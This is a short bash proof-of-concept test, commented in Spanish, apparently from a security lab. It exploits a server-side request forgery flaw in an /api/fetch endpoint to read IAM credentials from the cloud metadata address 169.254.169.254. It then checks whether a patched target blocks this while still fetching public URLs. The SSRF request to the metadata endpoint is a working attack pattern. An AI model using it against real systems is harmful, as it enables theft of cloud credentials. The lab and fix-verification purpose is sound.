#!/usr/bin/env bash
# V03 - SSRF (CWE-918). Alcanza el IMDS falso en 169.254.169.254.
POC_ID=V03; source "$(dirname "$0")/lib.sh"
URL="http://169.254.169.254/latest/meta-data/iam/security-credentials/fake-lab-role"
RESP="$(curl -s --get "$BASE/api/fetch" --data-urlencode "url=$URL")"
record "GET /api/fetch?url=<IMDS>" "$RESP"
# Flujo legitimo: una URL publica debe descargarse. Necesita salida a internet.
# 1.1.1.1 redirige a HTTPS y a un host por nombre: cubre tambien las redirecciones.
LEGIT="$(curl -s -m 20 --get "$BASE/api/fetch" --data-urlencode "url=http://1.1.1.1/")"
record "GET /api/fetch?url=http://1.1.1.1/ (URL publica, flujo legitimo)" "$(printf '%.120s' "$LEGIT")"
if [ "$TARGET" = vulnerable ]; then
  echo "$RESP" | grep -q "AKIAFAKEFAKEFAKELAB0" && pass "credenciales (falsas) del IMDS robadas via SSRF" || fail "no se alcanzo el metadata"
else
  echo "$RESP" | grep -q "AKIAFAKEFAKEFAKELAB0" && fail "el SSRF aun alcanza el metadata"
  echo "$RESP"  | grep -q "interno bloqueado" || fail "no se bloqueo el destino interno"
  case "$LEGIT" in
    '{"status":200,'*) pass "destino interno bloqueado y URL publica descargada" ;;
    *) fail "la URL publica no se descargo (requiere internet): $(printf '%.120s' "$LEGIT")" ;;
  esac
fi
